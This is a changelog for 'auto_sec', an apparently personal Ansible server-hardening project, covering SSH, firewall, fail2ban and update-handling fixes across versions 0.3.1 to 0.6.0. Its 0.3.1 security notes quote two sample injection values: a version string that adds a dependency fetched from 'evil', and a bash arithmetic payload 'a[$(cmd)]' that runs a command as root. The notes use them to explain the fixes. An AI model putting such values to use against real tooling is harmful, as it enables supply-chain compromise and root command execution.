    jail or section `sshd-slow` of yours (R03-F9); another jail would
    change (R03-F10); `sshd-slow` cannot follow your `sshd` jail
    (R03-F11). M03-F1 stops the step when it would do more than the plan
    showed. Notes N03-F8 to N03-F13.
  - Limits: it cannot catch a scan spread over many addresses with one
    or two tries each.
  - Where it was tested: in the lab, the config on five fail2ban builds
    and the behaviour on unprivileged fail2ban 1.0.2 and 1.1.0 servers.
    On GitHub's Ubuntu 22.04 and 24.04 runners (fail2ban 0.11.2 with
    iptables, 1.0.2 with nftables), the live case `c10`. On one real
    Ubuntu 24.04 server with its own `jail.local` and `recidive`: plan
    only, a check run and a real run. That run added `sshd-slow`, kept
    every ban, and fail2ban stayed the same process. `sshd-slow` banned
    24 addresses in its first seconds, from the last day's failed
    logins.

## [0.6.0] - 2026-11-18

**A full run that changes nothing on an existing server unless asked.** Each
server now says whether it is `existing` or `new`, every run prints a plan
first, and on an existing server auto_sec changes only what you name. It is a
personal research project, not a production service; read **Upgrading**
before you run it on a server set up by 0.1–0.5.

### Breaking

- New required per-host `autosec_server: existing | new`. The run stops
  until it is set (R00-1).
- Role 01 no longer creates `deploy_user` or writes a sudo rule unless
  `deploy_user_account: create` (the default with `new` when it is
  `ssh_admin_user`). An existing account is never changed, and a new
  account gets no extra groups.
- Role 01 no longer sets kernel settings. The lines 0.1–0.5 wrote in
  `/etc/sysctl.conf` stay, as yours.
- Role 03 runs no ufw command on an active ufw, and never runs
  `ufw default` on its own. It turns ufw on only when ufw is inactive and
  `firewall_state: enabled`. 80/443 are no longer opened by default; list
  them in `firewall_inbound`. `egress_lockdown: false` leaves the
  outgoing policy alone.
- fail2ban and unattended-upgrades are no longer installed on `existing`
  servers by default.
- Roles 08 and 09 change nothing in 0.6 (#18). They install nothing,
  write nothing and no longer delete `hardening.rules`. The detector
  variables do nothing.
- `cve_watch_enabled` defaults to false.
- The report is written only on the controller.
- `site.yml` runs one host at a time, and refuses several hosts without
  `-l` (#12; an empty `-l ""` counts as none).
- High mode needs `fwknop_pcap_intf`.

### Fixed

- Overwriting `/etc/sudoers.d/<user>`, and changing an existing account's
  shell and groups.
- Rewriting `/etc/sysctl.conf` and re-applying it whole.
- #8: the hardcoded 80/443, allow→limit, an operator deny turned into
  allow, and lost comments.
- Two full ufw restarts on every run.
- The README's claims about the office rule and ICMP redirects.
- Deleting the operator's `hardening.rules`.
- Unguarded installs of auditd, audispd-plugins, inotify-tools, rsyslog,
  python3 and iproute2.
- needrestart restarting services during auto_sec installs.
- The apt module installing python3-apt by itself.
- Role 10 failing without `client_name`/`client_domain` or without ufw.
- #10: unmeasured report claims.
- Role 11 skipping the OS count without `app_dir`.
- Role 04 copying a host fact into its config.
- `--check` failing on a new server.
- `unattended_upgrades_enabled: keep` removing auto_sec's own
  `51autosec-unattended-upgrades` (it could turn the updates off). Only
  `auto` removes it now.
- Layer 05 changing an existing `app` account's shell and the owner of an
  existing `app_dir` (R05-3, R05-4).
- Layer 07 overwriting `/opt/backup/*` and `/etc/logrotate.d/backup`
  files that are not auto_sec's (R07-2).

### Added

- The run plan with a plan id, `-e autosec_plan_only=true`, and
  `autosec_require_approval` / `-e autosec_approve=<id>` (R00-4, R00-5).
  The id covers the packages to install and the values auto_sec's files
  get.
- `autosec_confirm_hosts` and `autosec_serial` (both `-e`).
- The shared package check (`roles/autosec-apt`).
- The ufw turn-on checks (`auto-sec-ufw-turnon`), and the undo guard's
  `--ufw` mode: a revert turns ufw off, then puts its four files back. The
  boot-time undo unit now also runs before `ufw.service`.
- `deploy_user_account`, `firewall_state`, `firewall_ssh_rule`,
  `firewall_inbound`, `firewall_closed_ok`, `firewall_revert_seconds`
  (120–3600).
- Refusal and note IDs (R00-…, R01-A…, R01-U1, R03-W…, R03-F…, R05-…,
  R07-…, R11-…, M…, P1–P5, N…, W08-1, W09-1) at the start of the
  messages or task names.
- The wizard asks `existing` or `new`, the admin account, the ports to
  keep open, the CVE watch and approval. Its detector questions are gone.
- CI jobs `site-semantics`, `ufw-semantics`, `autosec-apt-semantics`,
  `report-semantics`, `cve-semantics`, `legacy-semantics`,
  `full-adopt-live`, `full-new-live` (with the planned `ufw-live` cases),
  `apt-guard-live` and `legacy-live`, and a static check that every role
  emits its plan and that refusal IDs are unique.

### Upgrading

- Add `autosec_server` to every host: `new` for hosts auto_sec set up
  from scratch (they keep 0.5's management, minus kernel settings and
  detection; nothing is removed), `existing` for everything else.
- `deploy` stays as it is. A `/etc/sudoers.d/deploy` with 0.1–0.5's exact
  bytes is kept in both modes (N01-A2). If you deleted that file on
  purpose, `create` refuses (R01-A3), so your choice stands. Use
  `create` only where 0.5's file still exists, or where you want
  auto_sec's rule.
- The 7 kernel lines in `/etc/sysctl.conf` stay (N01-K2). To remove
  them: delete the lines, then run `sudo sysctl --system`. On Debian 13
  move them to `/etc/sysctl.d` (N01-K1).
- ufw: the 0.x rules are now your rules. A 0.x office rule behind
  `limit` gets a note with the delete/prepend commands (N03-W3); auto_sec
  does not move it. A high-mode host from 0.1–0.3 without an SSH rule
  gets N03-W9: run `sudo ufw limit <port>/tcp` yourself.
- fail2ban: 0.5's `00-autosec.conf` stays under `keep` (N03-F1). `true`
  continues 0.5's management.
- Updates: 0.5's `51autosec-unattended-upgrades` (from `true`) stays
  under `keep` (N01-U1). `keep` together with a reboot, origins or
  blacklist value stops the run if the rewritten file would change the
  update switches (R01-U1): set `true` or `auto` then.
- `office_static_ip` is used only where auto_sec writes: its fail2ban
  file (`true`) and a ufw it turns on. With `keep`, put the address in
  your own `jail.local` and ufw rules.
- Detection: everything stays, with W08-1 and W09-1. Active mode stops
  the run at its first step (R00-3) until you stop the detectors. See
  README "Removing the 0.1-0.5 detection suite".
- CVE watch: an old timer stays when `cve_watch_enabled` is false
  (N11-1, with the removal commands). Set it to true, with `app_dir`, to
  keep it.
- Old `/root/security-report-*.md` files on servers are not deleted.
- Start with `-e autosec_plan_only=true` and read the plan.

### Known limitations

- needrestart runs at your next apt run (nightly unattended-upgrades on
  Ubuntu 24.04).
- Sudo rules from LDAP/sssd, Runas aliases and `ALL` user lists are not
  scanned. A line with a netgroup (`+name`) counts as naming the account.
- The ufw turn-on and the undo guard's `--ufw` mode were checked in a lab
  (the ufw code of Ubuntu 22.04/24.04 and Debian 12/13) and on GitHub's
  Ubuntu 24.04 runner, never on a real server yet. Its
  `Before=ufw.service` boot ordering has not been tested with a reboot.
- Detection is not managed until 0.7.
- Tested on GitHub's Ubuntu 22.04 and 24.04 runners: every live job,
  including a full run on an existing server set up like the canary
  (`full-adopt-live`) and on a new server (`full-new-live`). And on one
  real Ubuntu 24.04 server already in use (`existing`): the plan only,
  `--check` and a real run changed nothing there (its files under /etc,
  packages, accounts, running services, ufw and fail2ban were the same
  before and after). Not yet run on a real new server, and not tested
  live on Debian.
- Role 02's freshness check (P6) looks for sshd's last reload in the
  journal. If the journal no longer has it, the run refuses and asks you
  to reload sshd once. On a busy server that can happen quickly: in a
  test on Ubuntu 22.04, an audit rule for every root command wrote
  hundreds of MB into the journal in minutes.
- Role 01 writes no sudo rule while `visudo -c` fails (R01-A5), also for
  a sudo file that only has mode 0644 (sudo itself accepts it; GitHub's
  runners ship one). The message shows visudo's own line.

## [0.5.0] - 2026-11-08

**fail2ban, automatic updates, hostname and timezone (#2, #3, #7).** A
full run no longer replaces your fail2ban or update files, no longer
turns on automatic reboots, and leaves the hostname and timezone alone.
Read **Upgrading** before you run
it on a server that auto_sec 0.1–0.4 set up.

### Breaking

- **Role 03 no longer writes `/etc/fail2ban/jail.local` (#2).** It
  writes only `/etc/fail2ban/jail.d/00-autosec.conf`. fail2ban reads
  that file before `jail.local` and the other `jail.d` files, so your
  values win.
- auto_sec's fail2ban values are now the variable `fail2ban_defaults`,
  with the same values as before (`bantime` 1h, escalating with factor
  2, `findtime` 10m, `maxretry` 4). They are fail2ban `[DEFAULT]`
  values. `fail2ban_defaults: {}` sets none. `backend = systemd` is no
  longer written.
- **No nginx jails from role 03.** The old `nginx-http-auth` and
  `nginx-botsearch` jails read the journal and never matched anything.
  Role 05 (only when `app_type` is set) now adds working ones
  (`backend = auto`) in `/etc/fail2ban/jail.d/00-autosec-nginx.conf`,
  after it has installed nginx (`fail2ban_nginx_jails: false` turns
  them off). A host where nginx is yours gets none.
- **The `restart fail2ban` handler is removed.** fail2ban is reloaded
  only when its effective config changes, and a reload keeps the bans.
  Only the `sshd` jail is restarted, and only when its port or action
  changes. A fail2ban that was installed before the run keeps its
  state: auto_sec no longer restarts or enables it.
- **Role 01 writes at most
  `/etc/apt/apt.conf.d/51autosec-unattended-upgrades` (#3)**, and only
  for a setting you chose; with the defaults it writes no apt file. It
  no longer replaces `50unattended-upgrades` (except the one-time
  restore in **Upgrading**, on request) and no longer writes
  `20auto-upgrades`.
- **`unattended_upgrades_enabled: auto` (the default) writes no update
  switch.** It installs `unattended-upgrades` if it is missing, and the
  package's own setup turns the updates on. So
  `dpkg-reconfigure unattended-upgrades` and your own interval keep
  working. A package you removed (dpkg state `rc`) is not installed
  again. `true` writes `"1"` (daily) into auto_sec's file and keeps the
  updates on.
- **Automatic reboots are no longer turned on (#3).** New
  `unattended_automatic_reboot`: `keep` (default), `true` or `false`.
  `true` needs `unattended_reboot_time`, quoted, for example `"03:30"`.
- `Unattended-Upgrade::Remove-Unused-Dependencies "true"` is no longer
  set.
- **The hostname and the timezone are left alone by default (#7).**
  `server_hostname` and `timezone` default to `keep`. Before, the
  timezone was set to `"UTC"` and the hostname to the inventory name on
  every run.
- **No `apt-get dist-upgrade` on every run.** Role 01 only installs
  missing packages; the nightly automatic updates do the rest. For a
  full upgrade, pass `-e apt_full_upgrade=true` for one run (the wizard
  adds it to the first run of a brand-new server).
- **Role 01 installs only `curl` (and `unattended-upgrades`), without
  their recommended packages.** It no longer installs git, htop, ncdu,
  age, apt-listchanges, python3-pip (which pulled in a compiler) or jq:
  no role uses them (role 07 installs age itself). It stops, before it
  changes anything, if installing a missing package would upgrade or
  remove a package you have (that can restart services), unless
  `apt_full_upgrade` is set.

### Fixed

- **#2:** a full run replaced `jail.local`. Your other jails (for
  example `recidive` and `nginx-bad-request`) disappeared and released
  their bans, and your stricter values were loosened.
- **#2:** nginx jails were turned on, also on hosts without nginx.
- **#3:** automatic reboots at 04:00 were turned on, with no way out. A
  server with a pending reboot rebooted the first night.
- **#3:** the origin list had no `#clear`, so another file's origins
  were added to it.
- **#7:** the hostname and timezone were changed on every run. A
  timezone change moved every cron job.
- **Debian hosts got no automatic updates at all.** The origins that
  0.1–0.4 wrote matched no Debian archive, while the report said
  updates were on.
- On Ubuntu, 0.1–0.4's file dropped the release pocket (which security
  fixes need for new dependencies) and the ESM infra updates.
- Installing the base packages could upgrade installed libraries (for
  example `libc6` through python3-pip's recommended compiler) and
  restart services.
- A full `--check` on a new server no longer fails in the fail2ban part.
- The client report claimed "fully patched", automatic updates "enabled"
  with a 04:00 reboot window, and "fail2ban active with escalating ban
  times", whatever the server did. It now prints what the run read:
  automatic updates on or off (and whether their timer runs), automatic
  reboot off or its time, a pending reboot, waiting updates, the sshd
  jail's values and the file they come from. The backup time printed
  `015:15` for hour 15; it is now `15:15`, with the server's timezone.

### Added

- **Read-only checks before any change**, in `pre_tasks` and also in
  `--check`:
  - fail2ban: fail2ban's own config reader runs on a copy of
    `/etc/fail2ban`, with and without auto_sec's file. The run shows
    what would change, the values the `sshd` jail uses, and the file
    each value comes from.
  - updates: apt itself reads a copy of `/etc/apt/apt.conf.d` with
    auto_sec's file added. The run shows which update settings would
    change.
- **Refusals:** auto_sec's fail2ban values would change a jail of
  yours; your fail2ban config does not load; a `jail.local` written by
  0.1–0.4; migrating it would make a jail stop ignoring an address;
  fail2ban runs a different config than its files; a file read before
  auto_sec's sets the same value; a file with auto_sec's name that
  auto_sec did not write (fail2ban and apt); a `50unattended-upgrades`
  written by 0.1–0.4; a file of yours read after auto_sec's apt file
  would cancel a choice; apt cannot read its configuration; installing
  a missing package would upgrade or remove one you have; an unknown
  timezone; a hostname change while a mail server listens on port 25,
  465 or 587.
- **Warnings and notes:** your own `ignoreip` hides `office_static_ip`;
  the `sshd` jail bans on another port than `ssh_port`; restarting the
  `sshd` jail releases its bans because fail2ban's database is off; a
  reload also loads your other unloaded fail2ban edits; automatic
  reboots are on (with the file and line that turns them on); a reboot
  is pending; automatic updates are off on purpose; Docker packages may
  be updated; the update timer is off; the cron jobs and timers a
  timezone change moves.
- New variables: `fail2ban_hardening_enabled`, `fail2ban_defaults`,
  `fail2ban_migrate_jail_local`, `fail2ban_nginx_jails`,
  `server_hostname`, `unattended_upgrades_enabled`,
  `unattended_automatic_reboot`, `unattended_reboot_time`,
  `unattended_origins` (`security`: security archives only),
  `unattended_exclude_docker`, `unattended_upgrade_blacklist`,
  `apt_full_upgrade`, `apt_migrate_unattended_upgrades`.
- `--tags fail2ban` runs the fail2ban part of role 03 alone.
- The wizard asks about automatic reboots and their time, Docker
  updates (Docker apps), the hostname, the timezone, and whether the
  server is brand-new.
- CI: `fail2ban-semantics` (five fail2ban builds, plus a real fail2ban
  1.0.2 server), `base-semantics` (five unattended-upgrades builds),
  live tests on GitHub's Ubuntu 22.04 and 24.04 VMs (`fail2ban-live`,
  `base-live`), and checks that no role writes `jail.local` or restarts
  fail2ban, and that `group_vars/all.yml` and the role defaults hold
  the same values.

### Upgrading

- **fail2ban on a host that 0.1–0.4 set up:** the run refuses its
  `jail.local` and shows what migrating changes. Then run once with
  `-e fail2ban_migrate_jail_local=true`: the file moves to
  `/var/lib/auto-sec/fail2ban/`. To keep the file as your own instead,
  add a comment line to it.
- On Ubuntu 22.04 and Debian 12, 0.1–0.4's fail2ban read the journal
  for the `sshd` jail. To keep that, add `backend: systemd` to
  `fail2ban_defaults`.
- If your office IP is banned now: `fail2ban-client unban <ip>`.
- **Update settings on a host that 0.1–0.4 set up:** when
  `50unattended-upgrades` is exactly 0.1–0.4's file, the run refuses
  and shows what putting the distro's file back changes. Then run once
  with `-e apt_migrate_unattended_upgrades=true`: the run keeps a copy
  in `/var/lib/auto-sec/backup/` and puts the distro's file back.
  Automatic reboots stop (unless you choose them), and on Ubuntu the
  release pocket and ESM infra updates come back. To keep the old file
  as your own instead, add a comment line to it (its 04:00 reboots then
  stay on unless you set `unattended_automatic_reboot: false`; the run
  warns). To put the distro's file back by hand:
  `cp /usr/share/unattended-upgrades/50unattended-upgrades /etc/apt/apt.conf.d/50unattended-upgrades`.
- **On Debian**, the first night after that migration may install many
  waiting updates (point releases too) and restart services, because
  0.1–0.4's file installed none. Set `unattended_origins: security`
  first to allow security updates only.
- Role 01 no longer installs git, htop, ncdu, age, apt-listchanges,
  python3-pip or jq. Those that 0.1–0.4 installed stay installed.
- To keep 0.4's behaviour: `unattended_automatic_reboot: true`,
  `unattended_reboot_time: "04:00"`, `server_hostname: <the inventory
  name>`, `timezone: "UTC"`.

### Known limitations

- A full run no longer replaces your fail2ban or update files, and no
  longer changes reboots, the hostname or the timezone. It adds its own
  `jail.d/00-autosec.conf` (and `51autosec-unattended-upgrades` only
  for an update setting you chose); the read-only checks show which
  effective values they change before anything is written. It still
  turns ufw on if it is off (only SSH, 80 and 443 stay open), creates
  the `deploy` user with passwordless sudo, writes kernel settings into
  `/etc/sysctl.conf`, installs `curl` and `unattended-upgrades` when
  they are missing, adds the detection roles, and stops at the report
  when `client_name` or `client_domain` is missing. See the README's
  Known limitations.
- Before a fail2ban reload, auto_sec compares only the jail list and
  each jail's `maxretry`, `findtime`, `bantime` and `ignoreip` with the
  running server. A reload also loads any other edit of yours that is
  not loaded yet (the run says so).
- `--tags fail2ban` does not update role 05's nginx jails (a run with
  `app` does).
- A fail2ban jail you add later without its own values uses
  `fail2ban_defaults`. The run checks your jails only while it runs.
- Tested on GitHub's Ubuntu 22.04 (fail2ban 0.11) and 24.04 (fail2ban
  1.0.2) runners, and in a lab on five unattended-upgrades builds. Not
  yet run on a real server, and not tested on Debian or fail2ban 1.1.
- A full `--check` on a new server still fails at role 03's ufw part,
  because ufw is not installed yet.

## [0.4.0] - 2026-11-08

**SSH lockout fixes.** This release changes how auto_sec handles SSH,
and it has breaking changes. Read **Upgrading** before you run it on a
server that already exists.

### Breaking

- **Role 02 no longer writes `/etc/ssh/sshd_config` (#1).** It writes
  only `/etc/ssh/sshd_config.d/00-autosec.conf` (mode 0600). The main
  file and the other drop-ins are left alone. `templates/sshd_config.j2`
  is removed.
- **You choose the login rules (#6).** `ssh_permit_root_login` (`keep`,
  `prohibit-password` or `"no"`) and `ssh_password_authentication`
  (`keep` or `"no"`) have **no default**. The run stops until both are
  set. `keep` leaves the server's current setting alone. auto_sec never
  writes `yes`.
- **Quote `"no"`.** Unquoted, YAML reads `no` as `false`, and the run
  stops with "quote it".
- **New `ssh_admin_user`** (default: `deploy_user`) and
  **`ssh_admin_public_keys`**. This is the account you and Ansible log
  in as. A stricter rule is applied only on a run where Ansible really
  is logged in as this account. Otherwise it waits, and the run says
  why.
- **`AllowUsers deploy` is gone.** By default there is no AllowUsers
  line. Set `ssh_allow_users` if you want one. It must contain
  `ssh_admin_user`.
- **`ssh_max_auth_tries` is removed.** The run stops if it is still set.
  Use `ssh_extra_settings: {MaxAuthTries: 3}` instead.
- **No more fixed extra settings.** These are no longer written by
  default: `MaxAuthTries 3`, `LoginGraceTime 20`, `MaxSessions 5`,
  `X11Forwarding no`, `AllowAgentForwarding no`, `AllowTcpForwarding no`,
  `ClientAliveInterval 300`, `ClientAliveCountMax 2`, `LogLevel VERBOSE`
  and `Subsystem sftp internal-sftp`. Set the ones you want in
  `ssh_extra_settings`. `Subsystem` is never written.
- **`ssh_port` no longer moves sshd (#5).** It must be the port sshd
  already listens on. To move the port, follow `docs/ssh-port.md`.
- **SSH keys are only added (#4).** They are never removed or rewritten.
  `exclusive: true` is gone. A missing key is appended as a new line;
  every other line of `authorized_keys` stays byte for byte. An
  `authorized_keys` (or `~/.ssh`) that is a symlink is left alone, with
  a warning.
- **The `restart sshd` handler is removed (#9).** SSH changes now load
  at once, under an undo timer.
- **Role 02 refuses** hosts that are not Debian-family, and OpenSSH
  older than 8.2. Set `ssh_hardening_enabled: false` to run the other
  roles there.
- **Local mode** (`ansible_connection: local`) only applies SSH settings
  that change nothing in the effective config. A real change stops the
  run before anything is written. Run it from your own computer instead.
  An SSH login from the server to itself (`ansible_host: 127.0.0.1`)
  counts as local mode too.
- **No `-e ansible_ssh_args` or `-e ansible_become`.** Extra vars would
  override the options of the login tests, so the run refuses them. Put
  extra ssh options in `ansible_ssh_common_args` instead.
- **Role 02 needs `ssh.service`.** Without `ssh.socket`, the sshd on
  `ssh_port` must be the main process of `ssh.service`; an sshd started
  another way is refused, because the reload would not reach it.
- **High mode keeps SSH visible.** Role 03 now adds the rate-limited SSH
  rule at both paranoia levels, and role 04 never deletes it. Hiding SSH
  behind fwknop returns in a later release. A high-mode host set up by
  0.1–0.3 has no SSH rule until role 03 runs or you add it: see
  **Upgrading**.
- `paranoia_level` must be `standard` or `high`.
- `office_static_ip` must not be one of the server's own addresses.
- At most `ssh_max_hosts_per_run` hosts (default 5) get an SSH change in
  one run. Use `-l` for more.

### Fixed

- **#1:** the main `sshd_config` was replaced by a file without
  `Include`. Provider settings and hand-made drop-ins silently stopped
  working.
- **#4:** every run deleted all other SSH keys of the deploy user.
- **#5:** on Ubuntu 24.04, changing `ssh_port` could leave sshd on the
  old port while the firewall opened only the new one. The next reboot
  or SSH update then switched ports. auto_sec now refuses a wrong
  `ssh_port`, and a hidden `ssh.socket` port switch, before it changes
  anything.
- **#6:** root login and passwords were always turned off, and the key
  was never tested. Now it is your choice per host. A stricter rule is
  applied only after a key login works on a brand-new connection.
- **#9:** new SSH settings were written early, but loaded only at the
  end of the run, or later by surprise (at a reboot or an update). Now
  they load at once, a fresh login is tested, and a failure undoes the
  change automatically.
- The wizard's first-run command used `-u root`, but the inventory's
  `ansible_user` wins over `-u`, so the first run could not connect. It
  now uses `-e ansible_user=root`, and explains the second run.
- In local mode, the wizard offered the server's own IP as the
  break-glass IP. It no longer does, and the run refuses it.
- A typo in `paranoia_level` silently skipped the SSH firewall rule.
- High mode enabled ufw with no SSH rule, and deleted the rule before
  checking fwknopd. Now the SSH rule exists at both levels, ufw is
  enabled only while it is inactive and only when that rule exists, and
  role 04 checks that fwknopd is active.
- The report claimed SSH settings that were not active. It now prints
  the effective `sshd -T` values, and says "SSH login NOT hardened" when
  that is true.
- The wizard said re-running is always safe, and suggested cron. Both
  are removed (see Known limitations).

### Added

- **Checks before any change.** They run in `pre_tasks`, before role 01.
  They only read, and they also run in `--check`. The run stops on: a
  wrong `ssh_port`; a hidden `ssh.socket` port switch; SSH files changed
  after sshd last loaded them (every file sshd reads, whichever
  `Include` pulls it in); an undo that is still pending; an active ufw
  with no rule that lets a new SSH connection reach `ssh_port`. Checks
  that only protect role 02's own change (the trial run, the host cap,
  local mode) are skipped when the tags leave role 02 out, for example
  `--tags firewall`.
- **A trial run on a copy** of the SSH config, with a before/after diff
  of `sshd -T` (also in `--check`). A login setting you did not choose
  may not change, unless you pass
  `-e ssh_accept_unrequested_changes=true` for one run.
- **Key tests on a brand-new connection**, before and after the change,
  the way Ansible logs in.
- **`auto-sec-ssh-guard`**, an automatic undo timer (`ssh_revert_seconds`,
  default 300), and a boot unit that puts the old files back if the
  server reboots inside the window.
- **fail2ban ignores your IP during the run**, so failed tests cannot
  get you banned. The exception is removed at the end. While it is in
  place, the IP is kept only in `/run/auto-sec/f2b-ignore` and, once
  the undo is armed, in the guard's undo state under
  `/var/lib/auto-sec/ssh-guard`; both copies go when the change is kept
  or undone. If a run is interrupted before it can remove the
  exception, the next run removes it first (see SECURITY.md).
- A WARNING, "SSH login NOT hardened", while root or password login is
  still on.
- New variables: `ssh_hardening_enabled`, `ssh_admin_user`,
  `ssh_admin_public_keys`, `ssh_allow_users`, `ssh_extra_settings`,
  `ssh_migrate_sshd_config`, `ssh_accept_unrequested_changes`,
  `ssh_revert_seconds`, `ssh_max_hosts_per_run`, and
  `fail2ban_ignore_ips` (written to `jail.local` `ignoreip`, together
  with `office_static_ip`).
- `docs/ssh-port.md`: how to move the SSH port by hand, safely.
- The wizard asks for the admin login account and the two login
  choices, and says what the login rules will be.
- CI: sshd semantics on five OpenSSH builds (Ubuntu 22.04, 24.04 and
  26.04; Debian 12 and 13), guard unit tests, and live role tests on
  GitHub's Ubuntu 22.04 and 24.04 VMs.

### Upgrading

- Set `ssh_permit_root_login` and `ssh_password_authentication`. To
  change nothing about logins, use `keep` for both.
- Set `ssh_admin_user` to the account Ansible logs in as, and
  `ansible_user` to the same name. If you log in as root, set both to
  `root`.
- Remove `ssh_max_auth_tries`. Use `ssh_extra_settings.MaxAuthTries` if
  you want it.
- **Hosts set up by 0.1–0.3** have a main `sshd_config` without
  `Include`. The run refuses it, and prints today's effective values.
  This block keeps what 0.3 did:

  ```yaml
  ssh_admin_user: deploy
  ssh_permit_root_login: "no"
  ssh_password_authentication: "no"
  ssh_allow_users: [deploy]
  ssh_extra_settings: {MaxAuthTries: 3, LoginGraceTime: 20, MaxSessions: 5,
    X11Forwarding: "no", AllowAgentForwarding: "no", AllowTcpForwarding: "no",
    ClientAliveInterval: 300, ClientAliveCountMax: 2, LogLevel: VERBOSE}
  ```

  If 0.3 moved the port to N, first create
  `/etc/ssh/sshd_config.d/10-port.conf` with the line `Port N`. Then run
  once:
  `ansible-playbook -i inventory site.yml -l <host> --tags ssh -e ssh_migrate_sshd_config=true`.
  The stock `sshd_config` comes back, under the trial run and the undo
  timer. Small expected differences remain: `AcceptEnv`, `PrintMotd` and
  the `Subsystem` path.
- **A 0.3 `sshd_config` that was written but never loaded** is refused.
  Do not load it unless `deploy` can log in. Copy the stock file over it
  by hand, check `sshd -T`, reload with a second session open, test a
  new login, then run again.
- Keys deleted by older versions are gone. Add the ones you need to
  `ssh_admin_public_keys`.
- Keep private keys in WSL `~/.ssh`, not under `/mnt/c`.
- **High-mode hosts set up by 0.1–0.3** have no ufw rule for SSH: 0.3's
  fwknop role deleted it, so only a knock opens the port, for
  `fwknop_open_seconds`. A `--tags ssh` run does not add the rule back,
  and its login tests open new connections, so the run refuses with
  "none of its rules lets a new connection ... reach ssh_port". Add the
  rule first, from a session you opened after a knock:
  `sudo ufw limit <ssh_port>/tcp`. (A `--tags firewall` run also adds
  it, but it overwrites `jail.local`, #2.) Then do the migration run
  above. From then on SSH stays visible and rate-limited.
- On existing production hosts, use `--tags ssh` for now (see below).

### Known limitations

- **Full `site.yml` runs on existing production hosts are not yet
  safe.** They still overwrite `jail.local` (#2), turn on automatic
  reboots (#3), and change the hostname and timezone (#7). Use
  `--tags ssh` until those are fixed. Do not run the playbook from cron.
- Local mode cannot tighten SSH logins. Run from your own computer.
- High mode does not hide SSH in 0.4.0.
- The key test covers only the controller's path: its key and its IP.
  VS Code and other clients can still break in stage 2. Test them
  yourself first.
- **Tested on:** GitHub's Ubuntu 22.04 (ssh.service) and 24.04
  (ssh.socket) runners with a real sshd and systemd, on ansible-core
  2.16 and current, including a change that locks root out (undone),
  and a run killed mid-change (the timer reverts it, also across a
  `daemon-reload`). And on one real Ubuntu 24.04 server: stage 1, plus
  a reboot inside the undo window (the boot unit restored the file
  before `ssh.socket` started).
- **Not tested live:** Debian 12 and 13 (only their OpenSSH packages,
  unprivileged), stage 2 on a real server, migrating a real 0.1–0.3
  host, and the fwknop role.
- `--check` of a **full** run fails on a fresh server at role 03, which
  needs ufw and fail2ban already installed (older than 0.4.0). Preview
  the SSH part with `--check --diff --tags ssh`.
- The checks read data from the server (`sshd`, `systemctl`, `ss`, the
  journal, `SSH_CONNECTION`). They guard against mistakes, not against
  a server that is already compromised.

## [0.3.2] - 2026-10-14

### Fixed

- **CI was red on the v0.3.1 tag.** The new port check in
  `scripts/configure.sh` used `A && B || C`, which ShellCheck reports
  (SC2015) at its default severity. The check itself was correct; it is
  now a plain `if`. No runtime behaviour changed. The 0.3.1 checks were
  run locally at `-S warning`, which hides that class of note.
- `CONTRIBUTING.md` now lists the same ShellCheck command CI runs
  (`scripts/` and `tests/`, default severity).

## [0.3.1] - 2026-10-14

**Security release — completes 0.3.0. Upgrade promptly.**

### Correction to the 0.3.0 notes

The 0.3.0 entry below originally said *"59 issues were found and fixed."*
**Both parts of that were wrong.** The audit produced **89** findings — the 59
was counted before the last of five audit areas (the scripts, role 10 and
role 11) had finished — and 0.3.0 did not fix all of them. Overstating a
security fix is itself the kind of false assurance `SECURITY.md` classes as a
bug, so this is called out rather than quietly edited. This release fixes the
remainder; the findings deliberately left unchanged are listed at the end with
reasons, so the claim is checkable.

### Fixed — data from outside your control

- **`scripts/cve-pr.sh` — OSV data reached a regex replacement and package
  managers.** A fixed-version string from `api.osv.dev` was used as an
  `re.sub` *replacement*, where backslash escapes are interpreted: a value like
  `1.0\n-e git+https://evil/pkg` would add an attacker's dependency to the pull
  request you then merge. The replacement is now a function, so the version is
  inserted literally, and every package name and version is validated (no
  whitespace, control characters, backslash, quotes or leading `-`) before it is
  written to the plan, passed to a package manager, or used in a regex.
- **CVE scanner (role 11)** now validates package names (from lockfiles) and
  fixed versions (from OSV) per ecosystem, drops anything malformed, and builds
  the displayed fix command with `shlex.quote` so a copy-pasted command can never
  do more than it says.
- **The wizard trusted `api.ipify.org`.** Its response was offered as the
  default break-glass IP unvalidated; it is now only used if it parses as an IP.

### Fixed — the setup wizard (`scripts/configure.sh`)

- **YAML injection into `host_vars` (critical).** Values were written as
  `echo "key: \"${VAR}\""`, so a typed `"` or `\` broke out of the string and
  could add arbitrary keys — including ones preflight never checks. All 25 write
  sites now emit single-quoted YAML scalars, inside which YAML interprets nothing
  but `''`.
- A value containing a newline (typically a `.pub` file holding several keys)
  now **aborts** the wizard. Previously the guard ran inside `$(...)`, where an
  `exit` only ends the subshell, so the wizard carried on and wrote an empty
  value.
- `app_port`, the server address, the chat id and the bot token are validated as
  they are typed.
- **The bot token is no longer on a `curl` command line**, where any local user
  can read it with `ps`. That matters because in local mode the wizard runs on
  the server itself. Calls now pass the URL to `curl -K -` on stdin.

### Fixed — secrets in logs

- A failed Telegram alert logged the exception text, which **contains the
  request URL, which contains the bot token** — into journald, and on first
  deploy into Ansible's output. Only the status code is logged now.
- `no_log: true` added to the `watcher.conf` and `cve-watch.conf` template tasks
  (both render the token); 0.3.0 had missed them.

### Fixed — other

- `tests/redteam.sh` read integers from config into `$(( ))`. Bash arithmetic
  evaluates array subscripts, so a value like `a[$(cmd)]` executes `cmd` as root.
  Values must now be plain integers.
- Preflight now also validates `inventory_hostname` (a path component in the
  report), `app_port` (nginx `proxy_pass`), `pg_version` (a path component),
  `client_name` (the client-facing report) and `cve_watch_min_severity`.
  `ssh_port` is coerced with `| int` in the fwknop role too.
- An unfilled template now fails with a clear **"still a CHANGE_ME
  placeholder"** message instead of a misleading "unsafe shape".
- B2 key validation was relaxed to a permissive charset. Backblaze does not
  publish the key format, and a validator that rejects a real key is a bug of its
  own; only characters that could inject into `rclone.conf` are excluded.

### Deliberately not changed

Ten findings involve input that only the operator controls, in operator-only
tooling, where the realistic attacker would have to already own the operator's
machine. They are accepted rather than fixed:

- `bootstrap.sh` — `SECURE_DEPLOY_REPO` env var and the clone directory.
- `release.sh`, `cve-pr.sh` — the repo slug derived from your own `git remote`.
- `cve-pr.sh` — the `--branch` argument (quoted), and advisory summaries
  rendered as markdown into a PR description you review before merging.
- `configure.sh` — `eval "$RUN_CMD"`, built only from the validated server name.
- Role 02 — `ssh_public_key_file`, a path looked up on your own control machine.
- `tests/redteam.sh` — `app_users`, quoted, read from a root-owned file.
- Role 04 — the network interface name from host facts, which the kernel
  limits to 15 non-whitespace characters.

